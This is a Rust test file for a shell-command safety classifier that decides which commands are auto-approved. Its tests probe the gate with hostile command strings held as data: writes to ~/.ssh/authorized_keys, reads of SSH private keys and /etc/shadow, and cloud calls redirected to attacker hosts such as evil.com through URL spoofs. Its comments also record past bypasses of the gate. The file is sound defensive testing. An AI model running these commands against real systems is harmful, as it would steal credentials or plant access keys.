                if crate::is_safe_command(&format!("{} {flag} {SENSITIVE} in", cmd.name)) {
                    holes.insert((cmd.name.clone(), flag.clone()));
                }
            }
            // Subs too. Restricting the walk to top-level `parsed.command` is why
            // `vegeta report --output ~/.ssh/authorized_keys` was missed: the flag is declared
            // on the sub, so the guard never saw it.
            for sub in &cmd.sub {
                let declared: Vec<&String> = sub
                    .valued
                    .iter()
                    .filter(|f| OUTPUT_FLAGS.contains(&f.as_str()))
                    .chain(sub.write_flags.iter())
                    .collect();
                for flag in declared {
                    let probe = format!("{} {} {flag} {SENSITIVE} in", cmd.name, sub.name);
                    if crate::is_safe_command(&probe) {
                        holes.insert((format!("{} {}", cmd.name, sub.name), flag.clone()));
                    }
                }
            }
        }
    }

    // (a) A hole NOT on the worklist is a new/unacknowledged ungated write flag — fail closed.
    let mut unlisted: Vec<_> = holes.difference(&worklist).collect();
    unlisted.sort();
    assert!(
        unlisted.is_empty(),
        "NEW ungated output-flag writes ({}) — GATE (add a `[command.path_gate]` write role) or add \
             to tests/fixtures/output_flag_worklist.tsv with a verified format-only reason:\n{}",
        unlisted.len(),
        unlisted.iter().map(|(c, f)| format!("  {c} `{f}`")).collect::<Vec<_>>().join("\n"),
    );
    // (b) A worklist entry that is NO LONGER a hole has been gated — remove it (the fix
    // confirmation; keeps the ratchet shrinking and the worklist honest).
    let mut stale: Vec<_> = worklist.difference(&holes).collect();
    stale.sort();
    assert!(
        stale.is_empty(),
        "worklist entries no longer auto-approve — they are GATED now; remove them from \
             tests/fixtures/output_flag_worklist.tsv ({} stale):\n{}",
        stale.len(),
        stale.iter().map(|(c, f)| format!("  {c} `{f}`")).collect::<Vec<_>>().join("\n"),
    );
}

/// DISCOVERY ratchet for POSITIONAL last-arg writers — the class the flag-based
/// `ambiguous_output_flags_do_not_write_sensitive_paths` guard cannot enumerate (a converter whose
/// output is the LAST positional, not a flag: `cjxl in out`, `pdfunite a b out`). Signal: probe
/// every command `<cmd> <benign-input> ~/.ssh/authorized_keys`. A READER of that last positional
/// already denies (its read-gate blocks the sensitive read), so a command that AUTO-APPROVES is
/// either an ungated last-positional WRITER (gate it `shape = "last_write"`) or one that ignores
/// the extra arg (harmless — acknowledge on the worklist).
///
/// WHY a description heuristic, and what it does NOT promise. Behaviorally, a positional WRITER and
/// a command that IGNORES a trailing arg are indistinguishable — both auto-approve — so the raw
/// probe surfaces ~600 commands, ~99% harmless ignorers (`basename`, `date`, `bc`). The only signal
/// that separates them is the researched description (a writer's says it "converts/encodes/writes a
/// file"). So this ratchet is a best-effort DISCOVERY driver over the writer-shaped descriptions,
/// NOT a completeness proof: a writer whose description dodges every trigger word is missed here.
/// The fail-CLOSED guarantee for the writers we KNOW is the corpus test below
/// (`positional_and_output_dir_writers_gate_sensitive_paths`) — this test keeps NEW writer-shaped
/// commands from shipping ungated. The `declares_write_flag` exclusion is structural (not an `-o`
/// probe, which is confounded by unknown-flag denials and the `last_write` positional gate itself):
/// a command whose output is a declared write FLAG has input positionals, so its probe is a false
/// positive already covered by the flag guard; a `last_write` SHAPE declares no write flag, so
/// positional writers like `cjxl` are still covered.
#[test]
fn positional_last_arg_writers_are_gated_or_acknowledged() {
    const SENSITIVE: &str = "sc-probe-in.dat ~/.ssh/authorized_keys";
    let acknowledged: std::collections::HashSet<&str> = include_str!("../../tests/fixtures/positional_writer_worklist.tsv")
        .lines()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .filter_map(|l| l.split_whitespace().next())
        .collect();
    // A last-positional writer's researched description says it PRODUCES a file (converts/encodes/
    // decodes/renders/writes …). Kept deliberately broad on the object side ("output"/"file"/"to
    // …") so "writes a .jxl file" (cjxl) matches — an earlier narrow form that required "output"
    // silently skipped it. False positives just land on the worklist; the risk is a missed writer,
    // so err toward matching.
    fn writes_output(d: &str) -> bool {
        let d = d.to_ascii_lowercase();
        let action = ["convert", "render", "encode", "decode", "transcode", "compress", "writes", "produces", "emits"];
        let object = [
            "output", "writes a", "writes the", "creates a", "produces a", "to the file", "to a file", "to a new", "you name",
            "you supply", "last positional", "named output",
        ];
        action.iter().any(|a| d.contains(a)) && object.iter().any(|o| d.contains(o))
    }
    let mut candidates: Vec<&str> = super::TOML_REGISTRY
        .iter()
        .filter(|(name, spec)| *name == &spec.name && writes_output(&spec.description))
        .map(|(name, _)| name.as_str())
        .filter(|name| crate::is_safe_command(&format!("{name} {SENSITIVE}")))
        .filter(|name| !crate::pathgate::declares_write_flag(name))
        .filter(|name| !acknowledged.contains(name))
        .collect();
    candidates.sort();
    assert!(
        candidates.is_empty(),
        "commands auto-approving a sensitive LAST-positional write ({}) — GATE the writers \
             (`shape = \"last_write\"`) or add the harmless ones (ignores the arg) to \
             tests/fixtures/positional_writer_worklist.tsv:\n  {}",
        candidates.len(),
        candidates.join("\n  "),
    );
}

/// Regression corpus for the output-flag sweep's RESIDUAL classes (adversarial-review follow-ups):
/// positional last-arg writers (a converter whose output is the last positional, `shape =
/// "last_write"`) and output-DIRECTORY flags. These are NOT covered by
/// `every_declared_path_flag_actually_gates` (which probes only FLAG gates), so a shape gate could
/// silently regress. Each write of a sensitive target must deny; each benign worktree form allows.
#[test]
fn positional_and_output_dir_writers_gate_sensitive_paths() {
    const S: &str = "~/.ssh/authorized_keys";
    let deny = [
        format!("pdfunite a.pdf b.pdf {S}"),
        format!("ps2pdf in.ps {S}"),
        format!("pdf2ps in.pdf {S}"),
        format!("pdftops in.pdf {S}"),
        format!("pdfcrop in.pdf {S}"),
        format!("lame in.wav {S}"),
        format!("cjxl in.png {S}"),
        format!("djxl in.jxl {S}"),
        format!("sphinx-build src {S}"),
        format!("sphinx-build -M html src {S}"),
        format!("weasyprint in.html {S}"),
        format!("tiffcp in.tif {S}"),
        format!("mkdocs build -d {S}"),
        format!("mkdocs build --site-dir {S}"),
        format!("gs -o {S} x.ps"),
        // Positional last-arg writer audit (converters + in-place mutators):
        format!("dvipdf in.dvi {S}"),
        format!("eps2eps in.eps {S}"),
        format!("ps2pdfwr in.ps {S}"),
        format!("pfbtopfa in.pfb {S}"),
        format!("tiff2bw in.tif {S}"),
        format!("tiffcrop in.tif {S}"),
        format!("pal2rgb in.tif {S}"),
        format!("jpgicc in.jpg {S}"),
        format!("tificc in.tif {S}"),
        format!("heif-thumbnailer in.heic {S}"),
        format!("wkhtmltopdf in.html {S}"),
        format!("gdbm_dump db.gdbm {S}"),
        format!("pkgbuild --root ./r {S}"),
        format!("ps2ascii in.ps {S}"),
        format!("ps2ascii -- in.ps {S}"),
        "ps2ascii in.ps /usr/local/bin/x".to_string(),
        format!("fix-qdf in.pdf {S}"),
        format!("fix-qdf -- in.pdf {S}"),
        "ps2ascii ~/.ssh/id_rsa ./out.txt".to_string(),
        "fix-qdf ~/.ssh/id_rsa ./out.pdf".to_string(),
        // in-place mutators: sensitive as the sole/last positional …
        format!("wasm-strip {S}"),
        format!("llvm-strip {S}"),
        format!("llvm-objcopy in.o {S}"),
        format!("install_name_tool -id x {S}"),
        format!("indent {S}"),
        format!("PlistBuddy {S}"),
        // … and multi-file in-place (`positional = "write"`) must gate a NON-last sensitive arg:
        format!("nbstripout {S} ok.ipynb"),
        format!("afscexpand {S} ./b"),
    ];
    for c in &deny {
        assert!(!crate::is_safe_command(c), "must deny a sensitive write: {c}");
    }
    for c in [
        "pdfunite a.pdf b.pdf ./out.pdf", "sphinx-build src ./_build", "weasyprint in.html ./out.pdf", "tiffcp in.tif ./out.tif",
        "mkdocs build -d ./site", "gs -o ./out.pdf x.ps", "dvipdf in.dvi ./out.pdf", "tiff2bw in.tif ./out.tif", "jpgicc in.jpg ./out.jpg",
        "wasm-strip ./mod.wasm", "nbstripout ./a.ipynb ./b.ipynb", "ps2ascii in.ps ./out.txt", "ps2ascii in.ps",
        "fix-qdf in.pdf ./out.pdf", "fix-qdf in.pdf",
    ] {
        assert!(crate::is_safe_command(c), "benign worktree write must allow: {c}");
    }
}

/// An alias is a pure synonym: it MUST classify identically to its canonical name for every
/// input. A divergence is a bypass — the Homebrew g-alias path-gate hole was exactly this
/// (`gcat /etc/shadow` allowed while `cat /etc/shadow` denied).
/// `rgrep` is listed under `grep` and means `grep -r`, so that is what it must match.
#[test]
fn every_alias_matches_its_canonical_verdict() {
    const TAILS: &[&str] = &[
        "", "/etc/shadow", "~/.ssh/id_rsa", "--output /etc/x", "-o /etc/evil", "--outfile /etc/evil in", "./local.txt", "--help",
        "x > /etc/evil",
    ];
    let mut failures = Vec::new();
    for (key, spec) in super::TOML_REGISTRY.iter() {
        if key == &spec.name {
            continue;
        }
        let canonical = if key == "rgrep" { "grep -r" } else { spec.name.as_str() };
        for tail in TAILS {
            let av = crate::command_verdict(&format!("{key} {tail}"));
            let cv = crate::command_verdict(&format!("{canonical} {tail}"));
            if av != cv {
                failures.push(format!("  {key} vs {}: `{tail}` -> {av:?} != {cv:?}", spec.name));
            }
        }
    }
    assert!(failures.is_empty(), "alias/canonical verdict divergence (an alias must classify identically):\n{}", failures.join("\n"));
}

/// A `first_arg` GLOB admits an invocation on its first positional and — before
/// `glob_presents_unlisted_flag` — never looked at the rest of the line, so any flag rode along:
/// `aws iam list-users --endpoint-url http://evil.com` classified as an ordinary read while
/// redirecting an authenticated IAM call to an attacker host.
///
/// The fix is a per-family researched flag list, but ~240 AWS/Azure/GCP service groups cannot be
/// researched at once and denying them wholesale would break every cloud read. So an undeclared
/// family stays permissive, and this guard RATCHETS the un-migrated set: the command list and the
/// count both only shrink. A new glob family cannot join without either declaring its flags or
/// forcing an author to edit these numbers in review.
#[test]
fn no_new_unresearched_first_arg_family() {
    use super::types::DispatchKind;

    fn walk(prefix: &str, kind: &DispatchKind, out: &mut Vec<String>) {
        let unresearched = |pfx: &str, patterns: &[String], sa: &[String], v: &[String], out: &mut Vec<String>| {
            if patterns.iter().any(|p| p.ends_with('*')) && sa.is_empty() && v.is_empty() {
                out.push(pfx.to_string());
            }
        };
        match kind {
            DispatchKind::FirstArg { patterns, standalone, valued, .. } => {
                unresearched(prefix, patterns, standalone, valued, out);
            }
            DispatchKind::Branching { subs, first_arg, first_arg_standalone, first_arg_valued, .. } => {
                unresearched(prefix, first_arg, first_arg_standalone, first_arg_valued, out);
                for s in subs {
                    walk(&format!("{prefix} {}", s.name), &s.kind, out);
                }
            }
            _ => {}
        }
    }

    let mut found = Vec::new();
    for (name, spec) in TOML_REGISTRY.iter() {
        walk(name, &spec.kind, &mut found);
    }
    found.sort();

    // Commands that still own at least one unresearched glob family. Shrinks as the campaign
    // migrates them; a command NOT on this list may not introduce one.
    const GRANDFATHERED: &[&str] = &["aws", "az", "gcloud", "kubectl", "networksetup", "npm", "oci", "yarn"];
    let stray: Vec<&String> = found
        .iter()
        .filter(|f| {
            let cmd = f.split_whitespace().next().unwrap_or("");
            !GRANDFATHERED.contains(&cmd)
        })
        .collect();
    assert!(
        stray.is_empty(),
        "new unresearched `first_arg` glob family — declare `first_arg_standalone`/`first_arg_valued` \
         for it (a glob without a flag list admits ANY flag, including --endpoint-url): {stray:#?}",
    );

    // Exact count, so migrating one family and adding another nets out visibly instead of silently.
    const REMAINING: usize = 231;
    assert_eq!(
        found.len(),
        REMAINING,
        "unresearched glob-family count changed ({} now, {REMAINING} pinned). Migrating families? \
         lower the number. Adding one? justify it in review.",
        found.len(),
    );
}

/// A loopback-gated flag (`--endpoint-url`) is the one place a value decides whether an
/// authenticated call stays on this machine, so the gate has to hold at DISPATCH level and not just
/// in `netloc`'s own unit tests — a threading mistake between the two would leave `netloc` green
/// while every gated flag admitted anything.
///
/// Enumerates the registry, so a family that adopts the gate later is covered without editing this.
#[test]
fn every_loopback_gated_flag_rejects_a_spoofed_host() {
    use super::types::DispatchKind;

    // (invocation suffix, must it be allowed?) — the local forms a developer actually types, and
    // the spoofs that have to survive being threaded through dispatch.
    const CASES: &[(&str, bool)] = &[
        ("http://localhost:8000", true),
        ("http://127.0.0.1:8000", true),
        ("http://[::1]:4566", true),
        // userinfo carrying the local-looking name; the host is evil.com
        ("http://localhost@evil.com", false),
        // WHATWG reads `\` as a path separator, so the host is evil.com. Only reachable when the
        // backslash survives quoting — unquoted the shell eats it and the URL really does name
        // localhost, which is why the values below are single-quoted.
        ("http://evil.com\\@localhost", false),
        ("http://localhost.evil.com", false),
        ("http://evil.com", false),
        // loopback in fact, but an ambiguous spelling we decline to recognize
        ("http://2130706433", false),
    ];

    fn walk(prefix: &str, kind: &DispatchKind, out: &mut Vec<(String, String)>) {
        let collect = |pfx: &str, pats: &[String], lb: &[String], out: &mut Vec<(String, String)>| {
            if lb.is_empty() {
                return;
            }
            // A prefix glob admits anything after the prefix, so `describe-` + a letter is a valid
            // synthetic verb; an exact pattern is usable as-is.
            let Some(verb) = pats.first().map(|p| match p.strip_suffix('*') {
                Some(prefix) => format!("{prefix}x"),
                None => p.clone(),
            }) else {
                return;
            };
            for flag in lb {
                out.push((format!("{pfx} {verb}"), flag.clone()));
            }
        };
        match kind {
            DispatchKind::FirstArg { patterns, loopback_valued, .. } => {
                collect(prefix, patterns, loopback_valued, out);
            }
            DispatchKind::Branching { subs, first_arg, first_arg_loopback_valued, .. } => {
                collect(prefix, first_arg, first_arg_loopback_valued, out);
                for s in subs {
                    walk(&format!("{prefix} {}", s.name), &s.kind, out);
                }
            }
            _ => {}
        }
    }

    let mut gated = Vec::new();
    for (name, spec) in TOML_REGISTRY.iter() {
        walk(name, &spec.kind, &mut gated);
    }
    assert!(!gated.is_empty(), "no loopback-gated flag in the registry — this guard would be vacuous",);

    let mut wrong = Vec::new();
    for (invocation, flag) in &gated {
        for (host, want_allowed) in CASES {
            // Both spellings: a glued `--flag=value` and a space-separated pair must agree, or the
            // gate is bypassable by changing how the value is attached.
            // Single-quoted so the literal value reaches the classifier: an unquoted backslash is
            // consumed by the shell parser before any URL parsing happens.
            for cmd in [format!("{invocation} {flag} '{host}'"), format!("{invocation} {flag}='{host}'")] {
                let allowed = crate::is_safe_command(&cmd);
                if allowed != *want_allowed {
                    wrong.push(format!(
                        "{cmd} => {}, want {}",
                        if allowed { "ALLOWED" } else { "DENIED" },
                        if *want_allowed { "ALLOWED" } else { "DENIED" },
                    ));
                }
            }
        }
        // A gated flag with no value at all denies: the flag is meaningless without one, and
        // guessing would be the fail-open direction.
        let bare = format!("{invocation} {flag}");
        assert!(!crate::is_safe_command(&bare), "a loopback-gated flag with no value must deny: {bare}",);
    }
    assert!(wrong.is_empty(), "loopback gate wrong at dispatch level:\n{}", wrong.join("\n"));
}

/// Every sub that localizes when pointed at this machine must do so ONLY for a destination
/// `netloc` positively recognizes. Enumerates the registry, so a service researched
/// later is covered without touching this test.
///
/// This is the one place a value makes a command MORE permissive, so the spoofs matter more here
/// than anywhere else: if `http://localhost@evil.com` cleared the destination facets, a write to an
/// attacker's host would classify as a local edit.
#[test]
fn a_loopback_delta_applies_only_to_a_recognized_local_destination() {
    use super::types::DispatchKind;

    fn walk(prefix: &str, kind: &DispatchKind, out: &mut Vec<(String, String)>) {
        if let DispatchKind::Branching { subs, .. } = kind {
            for s in subs {
                let path = format!("{prefix} {}", s.name);
                if s.loopback_effect == super::types::LoopbackEffect::Localizes
                    && let Some(flag) = s.loopback_valued.first()
                {
                    out.push((path.clone(), flag.clone()));
                }
                walk(&path, &s.kind, out);
            }
        }
    }

    let mut subs = Vec::new();
    for (name, spec) in TOML_REGISTRY.iter() {
        walk(name, &spec.kind, &mut subs);
    }
    assert!(!subs.is_empty(), "no sub localizes on loopback — this guard would be vacuous");

    let mut wrong = Vec::new();
    for (path, flag) in &subs {
        // With no endpoint flag at all the sub keeps its remote facets, so a write that is
        // allowed locally must NOT be allowed against the real service. That is the property the
        // whole feature rests on: the destination, and only the destination, moves the verdict.
        if crate::is_safe_command(path) {
            wrong.push(format!("{path} (no endpoint) => ALLOWED, want DENIED"));
        }
        for host in ["http://localhost@evil.com", "http://evil.com", "http://localhost.evil.com", "http://2130706433"] {
            let cmd = format!("{path} {flag} '{host}'");
            if crate::is_safe_command(&cmd) {
                wrong.push(format!("{cmd} => ALLOWED, want DENIED"));
            }
        }
        // After a `--` terminator the token is a POSITIONAL, so the endpoint is never set and the
        // call goes wherever it would have gone. The admission walk already stops at `--`; if the
        // value lookup does not, the two layers disagree and the sub localizes on an endpoint the
        // tool will not use. That was live: it allowed a write to the real service.
        let after_terminator = format!("{path} -- {flag} http://localhost:8000");
        if crate::is_safe_command(&after_terminator) {
            wrong.push(format!("{after_terminator} => ALLOWED, want DENIED (flag is past `--`)"));
        }
    }
    assert!(wrong.is_empty(), "a loopback delta applied to a destination that is not this machine:\n{}", wrong.join("\n"),);
}

/// `sub_loopback_localizes` decided directly, not through `is_safe_command`.
///
/// End-to-end the delta is masked: `presents_unlisted_flag` denies a non-loopback endpoint before
/// the facets are ever cleared, so an end-to-end test passes even if the delta itself matched hosts
/// naively. The two layers share `netloc::is_loopback` and must stay INDEPENDENTLY correct — if a
/// future change relaxes admission (a service where a remote endpoint is legitimately allowed),
/// this is what still keeps a remote call from classifying as local.
#[test]
fn the_loopback_delta_applies_only_for_a_local_host() {
    let sub = |args: &[&str]| -> bool {
        let tokens: Vec<Token> = args.iter().map(|s| Token::from_test(s)).collect();
        super::sub_loopback_localizes(&tokens)
    };

    let base = ["aws", "dynamodb", "put-item", "--table-name", "t"];
    let with = |endpoint: &str| {
        let mut v = base.to_vec();
        v.push("--endpoint-url");
        v.push(endpoint);
        sub(&v)
    };

    assert!(with("http://localhost:8000"), "a local endpoint clears the destination facets");
    assert!(with("http://127.0.0.1:8000"), "dotted-quad loopback likewise");
    assert!(!with("http://evil.com"), "a remote endpoint keeps them");
    assert!(!with("http://localhost@evil.com"), "userinfo must not clear them");
    assert!(!with("http://localhost.evil.com"), "a subdomain must not clear them");
    assert!(!sub(&base), "no endpoint flag at all keeps the remote facets");

    // A destroy sub cannot opt in at all — the build refuses it — so it never localizes.
    let destroy = ["aws", "dynamodb", "delete-table", "--table-name", "t", "--endpoint-url", "http://localhost:8000"];
    assert!(!sub(&destroy), "a destroy sub never localizes, whatever its endpoint says");
}

/// Every sub that localizes on a loopback endpoint must refuse a GENERATED hostile host, not just
/// the handful in the table above.
///
/// The delta is the only place in the classifier where a value makes a command MORE permissive, so
/// its host check is the one that has to hold against inputs nobody thought to list. The generator
/// composes the shapes that have actually fooled URL parsers — a local-looking name in userinfo, as
/// a subdomain label, behind a path/query/fragment, and the numeric encodings of 127.0.0.1 — rather
/// than sampling random strings, which would almost never land near the boundary.
mod loopback_host_properties {
    use super::*;

    fn hostile_host() -> impl proptest::strategy::Strategy<Value = String> {
        use proptest::prelude::*;
        let local_looking = prop::sample::select(vec!["localhost", "127.0.0.1", "app.localhost", "[::1]"]);
        let real = prop::sample::select(vec!["evil.com", "attacker.net", "10.0.0.1", "example.org"]);
        let shape = 0usize..6;
        (local_looking, real, shape).prop_map(|(l, r, shape)| match shape {
            // userinfo: the host is what follows the LAST `@`
            0 => format!("http://{l}@{r}"),
            1 => format!("http://a@{l}@{r}"),
            // the local-looking name as a mere label of someone else's domain
            2 => format!("http://{}.{r}", l.trim_matches(['[', ']'])),
            // the authority ends at the path/query/fragment, so these are not the host
            3 => format!("http://{r}/{l}"),
            4 => format!("http://{r}#@{l}"),
            _ => format!("http://{r}?@{l}"),
        })
    }

    /// Numeric spellings that ARE 127.0.0.1 but that `netloc` declines to recognize. They must deny
    /// — being denied for a genuinely local endpoint is an inconvenience; the reverse is not.
    fn unrecognized_local_spelling() -> impl proptest::strategy::Strategy<Value = String> {
        use proptest::prelude::*;
        prop::sample::select(vec![
            "http://2130706433", "http://0x7f000001", "http://0177.0.0.1", "http://127.1", "http://127.0.0.01", "http://[::ffff:127.0.0.1]",
        ])
        .prop_map(String::from)
    }

    fn localizing_subs() -> Vec<(String, String)> {
        use super::super::types::{DispatchKind, LoopbackEffect};
        fn walk(prefix: &str, kind: &DispatchKind, out: &mut Vec<(String, String)>) {
            if let DispatchKind::Branching { subs, .. } = kind {
                for s in subs {
                    let path = format!("{prefix} {}", s.name);
                    if s.loopback_effect == LoopbackEffect::Localizes
                        && let Some(flag) = s.loopback_valued.first()
                    {
                        out.push((path.clone(), flag.clone()));
                    }
                    walk(&path, &s.kind, out);
                }
            }
        }
        let mut out = Vec::new();
        for (name, spec) in TOML_REGISTRY.iter() {
            walk(name, &spec.kind, &mut out);
        }
        out
    }

    proptest::proptest! {
        #![proptest_config(proptest::test_runner::Config::with_cases(500))]

        #[test]
        fn a_localizing_sub_refuses_every_hostile_host(host in hostile_host()) {
            let subs = localizing_subs();
            proptest::prop_assert!(!subs.is_empty(), "no localizing sub — this property would be vacuous");
            for (path, flag) in subs {
                for cmd in [
                    format!("{path} {flag} '{host}'"),
                    format!("{path} {flag}='{host}'"),
                ] {
                    proptest::prop_assert!(
                        !crate::is_safe_command(&cmd),
                        "localized on a host that is not this machine: {}", cmd,
                    );
                }
            }
        }

        #[test]
        fn an_unrecognized_local_spelling_denies(host in unrecognized_local_spelling()) {
            for (path, flag) in localizing_subs() {
                let cmd = format!("{path} {flag} '{host}'");
                proptest::prop_assert!(
                    !crate::is_safe_command(&cmd),
                    "recognized a spelling netloc deliberately declines: {}", cmd,
                );
            }
        }
    }
}

#[test]
fn a_passthrough_on_a_sub_that_is_not_a_plain_policy_is_rejected() {
    for extra in [
        "handler = \"php\"", "executor = \"file\"", "guard = \"--check\"", "require_any = [\"--check\"]", "write_flags = [\"-w\"]",
        "first_arg = [\"a\"]", "delegate_skip = 0", "allow_all = true",
    ] {
        let source = format!(
            r#"
            [[command]]
            name = "demo"
            [[command.sub]]
            name = "fmt"
            {extra}
            [command.sub.passthrough]
            guard = "--check"
            standalone = ["--check"]
            "#
        );
        assert_rejected(&source, "passthrough");
    }
}

#[test]
fn a_passthrough_on_a_plain_policy_sub_is_accepted() {
    load_one(
        r#"
        [[command]]
        name = "demo"
        [[command.sub]]
        name = "fmt"
        bare = false
        max_positional = 0
        [command.sub.passthrough]
        guard = "--check"
        standalone = ["--check"]
        "#,
    );
}

proptest::proptest! {
    /// Whatever non-policy modifiers a sub carries, a passthrough beside them is never accepted.
    #[test]
    fn a_passthrough_beside_any_non_policy_modifier_is_never_accepted(
        picks in proptest::sample::subsequence(
            vec![
                "handler = \"php\"",
                "executor = \"file\"",
                "guard = \"--check\"",
                "require_any = [\"--check\"]",
                "write_flags = [\"-w\"]",
                "first_arg = [\"a\"]",
                "delegate_skip = 0",
                "allow_all = true",
            ],
            1..=3,
        ),
    ) {
        let extra = picks.join("\n");
        let source = format!(
            "[[command]]\nname = \"demo\"\n[[command.sub]]\nname = \"fmt\"\n{extra}\n[command.sub.passthrough]\nguard = \"--check\"\nstandalone = [\"--check\"]\n"
        );
        proptest::prop_assert!(load_toml(&source, "test").is_err(), "{}", source);
    }
}

/// A file operand is judged by where it points, in every command that takes one.
///
/// A content reader or writer with no path role (no `[command.path_gate]`, no `pathgates.toml`
/// entry) takes ANY path: `funzip ~/.ssh/id_ed25519` printed the key while `zcat` of the same file
/// was refused, and `ziptool ~/.ssh/k.zip add a b` rewrote a file outside the workspace. Nothing in
/// the entry says which positionals are files, but its `examples_safe` do: an author who writes
/// `funzip ./out.zip` has written a file operand. So every `./` or `../` operand of every example is
/// replaced by a credential path, and the result must be refused.
///
/// Commands that name a path without reading or writing its content (`ls`, `stat`, `cd`) approve
/// such a probe rightly; they are listed in `tests/fixtures/credential_operand_worklist.tsv`, which
/// may only shrink. Examples whose file operands are spelled without `./` are not probed.
#[test]
fn a_credential_path_in_place_of_an_example_file_operand_is_refused() {
    const SECRET: &str = "~/.ssh/id_ed25519";
    let acknowledged: std::collections::BTreeSet<&str> = include_str!("../../tests/fixtures/credential_operand_worklist.tsv")
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .filter_map(|l| l.split('\t').next())
        .collect();
    let mut approved: std::collections::BTreeMap<&str, String> = std::collections::BTreeMap::new();
    let mut probed = 0usize;
    for (name, spec) in TOML_REGISTRY.iter() {
        if name != &spec.name {
            continue;
        }
        for example in &spec.examples_safe {
            for word in example.split_whitespace().skip(1).filter(|w| w.starts_with("./") || w.starts_with("../")) {
                let probe = example.replacen(word, SECRET, 1);
                probed += 1;
                if crate::is_safe_command(&probe) {
                    approved.entry(name.as_str()).or_insert(probe);
                }
            }
        }
    }
    assert!(probed > 200, "only {probed} example operands probed; the walk is not finding them");
    let unlisted: Vec<String> = approved
        .iter()
        .filter(|(name, _)| !acknowledged.contains(*name))
        .map(|(name, probe)| format!("{name}: {probe}"))
        .collect();
    assert!(
        unlisted.is_empty(),
        "a credential path in place of an example's file operand was APPROVED ({}). Give the operand a \
             path role (pathgates.toml or `[command.path_gate]`), or, for a command that names a path \
             without reading or writing it, list it in tests/fixtures/credential_operand_worklist.tsv:\n  {}",
        unlisted.len(),
        unlisted.join("\n  ")
    );
    let stale: Vec<&&str> = acknowledged.iter().filter(|name| !approved.contains_key(**name)).collect();
    assert!(stale.is_empty(), "listed in credential_operand_worklist.tsv but now refused; remove them: {stale:?}");
}

/// The example probe above reaches only commands whose `examples_safe` spell a file operand with
/// `./`, so ptar, xar and zipinfo, whose examples did not, were never probed while each read or
/// wrote a credential path it was given. So every command, and every subcommand, is also probed with
/// a credential path as its only operand (`zipinfo ~/.ssh/id_ed25519`, `kubectl diff ~/.ssh/…`).
/// One that approves it names the path without reading or writing its content, and is listed in
/// `tests/fixtures/credential_operand_bare_probe.tsv` with the probe; the list may only shrink, and a
/// command that starts refusing the probe must leave it.
#[test]
fn a_credential_path_as_the_only_operand_of_every_command_is_refused() {
    const SECRET: &str = "~/.ssh/id_ed25519";
    let listed: std::collections::BTreeSet<&str> = include_str!("../../tests/fixtures/credential_operand_bare_probe.tsv")
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();
    let mut approved: std::collections::BTreeSet<String> = std::collections::BTreeSet::new();
    let mut probed = 0usize;
    for (name, spec) in TOML_REGISTRY.iter() {
        if name != &spec.name {
            continue;
        }
        let mut probes = vec![format!("{name} {SECRET}")];
        if let DispatchKind::Branching { subs, .. } = &spec.kind {
            probes.extend(subs.iter().map(|sub| format!("{name} {} {SECRET}", sub.name)));
        }
        for probe in probes {
            probed += 1;
            if crate::is_safe_command(&probe) {
                approved.insert(probe);
            }
        }
    }
    assert!(probed > 2000, "only {probed} commands and subcommands probed; the walk is not finding them");
    let unlisted: Vec<&String> = approved.iter().filter(|probe| !listed.contains(probe.as_str())).collect();
    assert!(
        unlisted.is_empty(),
        "a credential path as the only operand was APPROVED ({}). Give the operand a path role, or, for a \
             command that names a path without reading or writing it, list the probe in \
             tests/fixtures/credential_operand_bare_probe.tsv:\n{}",
        unlisted.len(),
        unlisted.iter().map(|p| p.as_str()).collect::<Vec<_>>().join("\n")
    );
    let stale: Vec<&&str> = listed.iter().filter(|probe| !approved.contains(**probe)).collect();
    assert!(stale.is_empty(), "listed in credential_operand_bare_probe.tsv but now refused; remove them: {stale:?}");
}

/// `ruby -c` is decided by the interpreter handler's own parser, so no flag list names it; the
/// fallback's `doc_also_allowed` is the only thing that puts it in the generated command list.
#[test]
fn generated_ruby_docs_name_the_syntax_check() {
    let doc = crate::handlers::handler_docs()
        .into_iter()
        .find(|doc| doc.name == "ruby")
        .expect("ruby is documented");
    assert!(
        doc.description
            .contains("- Also allowed: `-c FILE` (parse-only syntax check that reads the named file and runs no code)"),
        "{}",
        doc.description
    );
}

struct ValuedProbeScope<'a> {
    label: String,
    before_sub: Option<&'a str>,
    after_sub: String,
    prefix: Vec<String>,
    valued: &'a [String],
    optional: &'a [String],
    word: &'a [String],
    first_arg_valued: &'a [String],
    first_arg_sample: Option<String>,
}

struct ValuedProbeScan {
    total_probed: usize,
    all_hits: std::collections::BTreeMap<(String, String), (crate::verdict::SafetyLevel, u8)>,
    reading: std::collections::BTreeMap<(String, String), u8>,
}

fn collect_toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
    for entry in std::fs::read_dir(dir).expect("read commands dir") {
        let path = entry.expect("dir entry").path();
        if path.is_dir() {
            collect_toml_files(&path, out);
        } else if path.extension().is_some_and(|ext| ext == "toml") {
            out.push(path);
        }
    }
}

fn sample_first_arg_token(patterns: &[String]) -> Option<String> {
    patterns.first().map(|p| p.strip_suffix('*').map_or_else(|| p.clone(), |base| format!("{base}x")))
}

fn collect_sub_valued_scopes<'a>(prefix: &str, subs: &'a [TomlSub], out: &mut Vec<ValuedProbeScope<'a>>) {
    for sub in subs {
        if sub.candidate.unwrap_or(false) || sub.deny.unwrap_or(false) {
            continue;
        }
        let label = format!("{prefix} {}", sub.name);
        let mut req = Vec::new();
        if let Some(guard) = &sub.guard {
            req.push(guard.clone());
        } else if let Some(first) = sub.require_any.first() {
            req.push(first.clone());
        }
        out.push(ValuedProbeScope {
            label: label.clone(),
            before_sub: None,
            after_sub: String::new(),
            prefix: req,
            valued: &sub.valued,
            optional: &sub.optional_valued,
            word: &sub.optional_word,
            first_arg_valued: &sub.first_arg_valued,
            first_arg_sample: sample_first_arg_token(&sub.first_arg),
        });
        collect_sub_valued_scopes(&label, &sub.sub, out);
    }
}

fn collect_cmd_valued_scopes<'a>(cmd: &'a super::types::TomlCommand) -> Vec<ValuedProbeScope<'a>> {
    let mut scopes = Vec::new();
    let mut cmd_req = Vec::new();
    if let Some(first) = cmd.require_any.first() {
        cmd_req.push(first.clone());
    }
    scopes.push(ValuedProbeScope {
        label: cmd.name.clone(),
        before_sub: None,
        after_sub: String::new(),
        prefix: cmd_req,
        valued: &cmd.valued,
        optional: &cmd.optional_valued,
        word: &cmd.optional_word,
